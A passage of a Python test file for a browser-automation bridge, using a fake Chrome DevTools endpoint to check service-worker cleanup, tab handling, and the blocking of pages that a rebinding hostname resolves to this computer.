        {"registrationId": "2", "scopeURL": "https://gone.example/", "isDeleted": True},
        "odd",
    ]
    during = [
        {"registrationId": "3", "scopeURL": "https://example.com/", "isDeleted": False},
        {"registrationId": "4", "scopeURL": "https://elsewhere.example/", "isDeleted": False},
        {"registrationId": "5", "scopeURL": "https://example.com/deleted/", "isDeleted": True},
        {"registrationId": "6"},
    ]
    chrome.after = {
        "ServiceWorker.enable": [
            {"method": "ServiceWorker.workerRegistrationUpdated", "params": {"registrations": before}}
        ]
    }
    chrome.paused = ["https://example.com/"]  # the tab loads a document of that origin
    chrome.network = [
        {"method": "ServiceWorker.workerRegistrationUpdated", "params": {"registrations": during}},
        {"method": "ServiceWorker.workerRegistrationUpdated", "params": {"registrations": None}},
    ]
    assert operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})["ok"] is True
    freezing = chrome.methods().index("Page.setWebLifecycleState", chrome.methods().index("Page.navigate"))
    unregistering = [index for index, call in enumerate(chrome.calls) if call["method"] == "ServiceWorker.unregister"]
    assert [chrome.calls[index]["params"] for index in unregistering] == [{"scopeURL": "https://example.com/"}]
    assert unregistering[0] > freezing  # after the freeze
    # an operation stopped before it had a tab unregisters nothing
    chrome.calls.clear()
    assert refused(home, user_home, "host.browser.snapshot", {}, watch=Watch(after=1)) == "off"
    assert "ServiceWorker.unregister" not in chrome.methods()
    assert hostchrome._origin("http://[::1") == ""


def test_a_tab_the_bridge_could_not_attach_to_is_neither_frozen_nor_closed(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """An operation that fails before it has the tab's session (the browser refuses to attach) leaves the kept tab as it
    is - nothing to freeze - and closes only its popups."""
    operate(home, user_home, "host.browser.snapshot", {})
    chrome.errors = {"Target.attachToTarget": {"code": -32000, "message": "No target with given id"}}
    chrome.calls.clear()
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    assert "Page.setWebLifecycleState" not in chrome.methods()
    assert "Target.closeTarget" not in chrome.methods()
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text()) == {"target": "T1"}


def test_a_document_the_browser_fetched_from_this_computer_is_never_shown(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """With documents read at their response (`NO_WORKERS`), the address the browser connected to comes from
    `Network.responseReceivedExtraInfo` (before the pause): a document of a name the browser resolved to this computer
    (`Loopback`) is failed, the operation ends and the tab is closed; an `EXEMPT` address and port is shown."""

    def fetched(request: str, url: str, space: str) -> list[Json]:
        extra = {
            "method": "Network.responseReceivedExtraInfo",
            "params": {"requestId": request, "resourceIPAddressSpace": space},
        }
        params = {
            "requestId": "F-" + request,
            "networkId": request,
            "request": {"url": url},
            "resourceType": "Document",
        }
        return [extra, {"method": "Fetch.requestPaused", "params": {**params, "responseStatusCode": 200}}]

    chrome.network = fetched("N1", "http://rebind.test/", "Loopback")
    assert refused(home, user_home, "host.browser.navigate", {"url": "http://rebind.test/"}) == "failed"
    assert {"requestId": "F-N1", "errorReason": "BlockedByClient"} in [
        call["params"] for call in chrome.calls if call["method"] == "Fetch.failRequest"
    ]
    assert not (home.path / hostchrome.TAB_FILE).exists()
    monkeypatch.setattr(hostchrome, "EXEMPT", frozenset({("127.0.0.1", 80)}))
    chrome.network = [
        *fetched("N2", "http://bridge.test/", "Loopback"),
        *fetched("N3", "http://example.com/", "Public"),
        *fetched("N4", "http://office.test/", "Local"),  # a host of a private network that is not this computer
    ]
    assert operate(home, user_home, "host.browser.navigate", {"url": "http://bridge.test/"})["ok"] is True
    fulfilled = [call["params"]["requestId"] for call in chrome.calls if call["method"] == "Fetch.fulfillRequest"]
    assert fulfilled == ["F-N2", "F-N3", "F-N4"]
    assert hostchrome.Browser.exempt(cast(Any, SimpleNamespace(resolved={})), "http://[::1") is False
    # Review 2 of #1044 at aab3c99, defect 3: from an address space other than `Public` although the system resolved
    # only public addresses (this computer's own address in its network): failed at its response, the tab closed
    for space, name in (("Local", "lan.test"), ("Private", "lan6.test")):
        chrome.calls.clear()
        chrome.network = fetched("N5", f"http://{name}/", space)
        assert refused(home, user_home, "host.browser.navigate", {"url": f"http://{name}/"}) == "failed", space
        assert {"requestId": "F-N5", "errorReason": "BlockedByClient"} in _sent(chrome, "Fetch.failRequest")
        assert not (home.path / hostchrome.TAB_FILE).exists()
    # `Unknown` - a response through a proxy (Review 2 of #1044 at a349734, defect 4) - is no finding here
    chrome.calls.clear()
    chrome.network = fetched("N6", "http://lan.test/", "Unknown")
    assert operate(home, user_home, "host.browser.navigate", {"url": "http://lan.test/"})["ok"] is True
    assert [call["requestId"] for call in _sent(chrome, "Fetch.fulfillRequest")] == ["F-N6"]


def test_which_documents_came_from_elsewhere_than_their_name_resolved_to(chrome: FakeChrome) -> None:
    """`Browser.elsewhere` and `public_address` (Review 2 of #1044 at aab3c99, defect 3)."""
    browser = hostchrome.Browser(chrome.url, time.monotonic() + 5)
    try:
        assert browser.elsewhere(None, "http://lan.test/") is False  # no space reported
        assert browser.elsewhere("Public", "http://lan.test/") is False
        assert browser.elsewhere("Loopback", "http://example.com/") is True
        assert browser.elsewhere("Local", "http://office.test/") is False
        assert browser.elsewhere("Local", "http://unknown.test/") is False  # failed at its request already
        assert browser.elsewhere("Local", "http://[::1") is True
    finally:
        browser.close()
    one = ".".join(["1"] * 4)
    assert hostchrome.public_address(one) is True
    assert hostchrome.public_address("::ffff:" + one) is True
    assert hostchrome.public_address(PRIVATE) is False
    assert hostchrome.public_address("not an address") is False
    assert hostchrome.public_address("127.0.0.1") is False
